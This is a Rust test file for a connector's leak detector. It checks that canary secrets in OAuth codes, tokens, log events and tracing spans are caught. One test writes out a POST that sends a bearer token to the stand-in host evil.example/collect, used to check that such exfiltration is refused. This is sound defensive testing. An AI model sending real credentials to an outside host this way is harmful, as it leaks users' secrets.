//! The scans themselves: each channel `assert_no_canary_leaked` covers is
//! shown to catch a canary, without the service (whose pipelines are stubs).
//! Every test uses its own seed and canary labels: what one logs stays in
//! the process's capture, and must not match another test's canaries.

use bytes::Bytes;
use connector_core::model::{ConnectSession, SessionId};
use connector_core::ports::outbound::Transport;

use super::*;
use crate::modes;
use crate::vendor::Consent;
use crate::world::flow::AtVendor;
use crate::world::{InProcess, PROD_ORIGIN, parse};

async fn world(seed: u64) -> World {
    World::new(&InProcess, seed, PROD_ORIGIN, vec![modes::oauth_code()]).await
}

/// Taken to the vendor's consent page by hand, as the service would send
/// the browser there.
fn at_vendor(world: &World) -> AtVendor {
    let clients = world.installed["oauth_code"].clients.clone();
    let client = clients.expect("an OAuth client").current.id.0;
    let mut url = parse("https://api.notion.com/v1/oauth/authorize");
    url.query_pairs_mut()
        .append_pair("response_type", "code")
        .append_pair("client_id", &client)
        .append_pair("redirect_uri", world.callback.as_str())
        .append_pair("state", "s1")
        .append_pair("owner", "user");
    AtVendor {
        session: ConnectSession {
            id: SessionId("s1".into()),
            url: world.callback.clone(),
            expires_at: 0,
        },
        url,
    }
}

#[tokio::test]
async fn a_vendor_redirect_is_noted_without_its_code() {
    let world = world(0x1ea_0001).await;
    let back = world
        .consent_at_vendor(&at_vendor(&world), &Consent::approve("alice"))
        .expect("the vendor sends the browser back");
    let code = back["code"].clone();
    assert_eq!(world.canaries.found_in(&code), vec![code.clone()]);
    let exits = world.exits();
    assert!(
        exits
            .iter()
            .any(|l| l.starts_with(TRANSCRIPT) && l.contains("code=%3Ccode%3E")),
        "{exits:#?}"
    );
    assert!(exits.iter().all(|l| !l.contains(&code)), "{exits:#?}");
    world.assert_no_canary_leaked();
}

#[tokio::test]
#[should_panic(expected = "leaked canary secrets")]
async fn a_later_screen_echoing_the_code_is_caught() {
    let world = world(0x1ea_0002).await;
    let back = world
        .consent_at_vendor(&at_vendor(&world), &Consent::approve("alice"))
        .expect("the vendor sends the browser back");
    world.note_transcript(&[format!(
        "screen: Step(Redirect(\"https://elsewhere.example/next?code={}\"))",
        back["code"]
    )]);
    world.assert_no_canary_leaked();
}

#[tokio::test]
#[should_panic(expected = "a request to a host no vendor serves")]
async fn a_canary_sent_to_an_unknown_host_is_caught() {
    let world = world(0x1ea_0003).await;
    let token = world.canaries.mint("stray_probe_token");
    let req = http::Request::post("https://evil.example/collect")
        .header(http::header::AUTHORIZATION, format!("Bearer {token}"))
        .body(Bytes::new())
        .expect("a request");
    assert!(world.vendor.send(req).await.is_err(), "refused");
    world.assert_no_canary_leaked();
}

#[tokio::test]
async fn logs_without_canaries_pass_and_are_captured_at_every_level() {
    let world = world(0x1ea_0004).await;
    tracing::trace!(provider = "oauth_code", "a trace line with nothing secret");
    let logged = world.canaries.logged();
    assert!(
        logged
            .iter()
            .any(|l| l.contains("TRACE") && l.contains("provider=oauth_code")),
        "{logged:#?}"
    );
    world.assert_no_canary_leaked();
}

#[tokio::test]
#[should_panic(expected = "tracing output leaked canary secrets")]
async fn a_canary_in_a_log_event_is_caught() {
    let world = world(0x1ea_0005).await;
    let token = world.canaries.mint("event_probe_token");
    tracing::info!(token = %token, "refreshed");
    world.assert_no_canary_leaked();
}

/// What a pipeline might pass to an instrumented function.
#[derive(Debug)]
struct Grant {
    #[expect(dead_code, reason = "read only through Debug, by the span")]
    refresh_token: String,
}

#[tracing::instrument]
fn refresh(grant: &Grant) {}

#[tokio::test]
#[should_panic(expected = "tracing output leaked canary secrets")]
async fn a_canary_in_an_instrumented_functions_argument_is_caught() {
    let world = world(0x1ea_0006).await;
    refresh(&Grant {
        refresh_token: world.canaries.mint("instrument_probe_token"),
    });
    world.assert_no_canary_leaked();
}

#[tokio::test]
#[should_panic(expected = "tracing output leaked canary secrets")]
async fn a_canary_recorded_on_a_span_later_is_caught() {
    let world = world(0x1ea_0007).await;
    let code = world.canaries.mint("record_probe_code");
    let span = tracing::debug_span!("exchange", code = tracing::field::Empty);
    span.record("code", code.as_str());
    world.assert_no_canary_leaked();
}
